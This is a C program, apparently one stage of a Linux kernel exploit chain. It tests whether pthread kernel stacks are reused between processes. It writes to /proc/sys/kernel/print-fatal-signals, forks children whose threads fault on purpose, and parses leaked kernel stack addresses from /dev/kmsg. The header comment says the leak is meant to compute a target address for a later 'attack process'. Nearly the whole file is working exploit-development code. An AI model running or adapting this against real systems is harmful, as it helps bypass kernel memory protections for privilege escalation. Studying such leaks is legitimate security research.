/* Does a pthread's KERNEL stack get reused across successive processes?
 *
 * This is the missing measurement.  Round 16 found:
 *   - only "main thread walks a sibling pthread" reaches the assertion
 *   - pthread stacks are NOT in the same pool as fork-child stacks (0/6)
 *   - so we cannot learn the pthread stack from a fork leak
 *
 * But if pthread stacks THEMSELVES are reused between processes (like fork
 * stacks are, 4/6), then we can:
 *   1. throwaway process: create a pthread that faults -> leak s_pthread
 *   2. attack process   : create a pthread, let it block+ioctl, main walks it
 *      and if its stack == s_pthread, A = s_pthread + 0x3870 is correct.
 *
 * So: fork N children; each creates exactly one pthread which faults; collect
 * the leaked stacks and see how often consecutive ones agree.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/wait.h>
#include <unistd.h>

static uint64_t read_stack_leak(int timeout_ms)
{
    int fd = open("/dev/kmsg", O_RDONLY | O_NONBLOCK);
    if (fd < 0) return 0;
    char b[8192];
    uint64_t found = 0;
    for (int i = 0; i < 400000 && timeout_ms > 0; i++) {
        ssize_t n = read(fd, b, sizeof b - 1);
        if (n <= 0) { if (errno == EAGAIN) { usleep(1000); timeout_ms--; continue; } break; }
        b[n] = 0;
        char *p = strstr(b, "task.stack: ");
        if (p) found = strtoull(p + 12, NULL, 16);
    }
    close(fd);
    return found;
}

static void *fault_thread(void *a) { (void)a; volatile int *p = (volatile int *)0x12345000; *p = 1; return NULL; }

static uint64_t leak_pthread_stack(void)
{
    pid_t c = fork();
    if (c == 0) {
        pthread_t t;
        pthread_create(&t, NULL, fault_thread, NULL);
        pthread_join(t, NULL);
        _exit(0);
    }
    uint64_t s = 0;
    for (int i = 0; i < 200 && !s; i++) { s = read_stack_leak(100); if (!s) usleep(20000); }
    int st; waitpid(c, &st, 0);
    return s;
}

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    int fd = open("/proc/sys/kernel/print-fatal-signals", O_WRONLY);
    if (fd >= 0) { write(fd, "1\n", 2); close(fd); }

    uint64_t prev = 0;
    int same = 0, n = 12;
    uint64_t lo = ~0ull, hi = 0;
    for (int i = 0; i < n; i++) {
        uint64_t s = leak_pthread_stack();
        if (s) { if (s < lo) lo = s; if (s > hi) hi = s; }
        printf("[pr] %2d: pthread stack = %#llx%s\n", i, (unsigned long long)s,
               (s && s == prev) ? "  <-- SAME AS PREVIOUS" : "");
        fflush(stdout);
        if (s && s == prev) same++;
        if (s) prev = s;
        usleep(50000);
    }
    printf("[pr] reuse %d/%d, window %#llx..%#llx (span %#llx = %llu objs)\n",
           same, n - 1, (unsigned long long)lo, (unsigned long long)hi,
           (unsigned long long)(hi - lo), (unsigned long long)((hi - lo) / 16384 + 1));
    return 0;
}
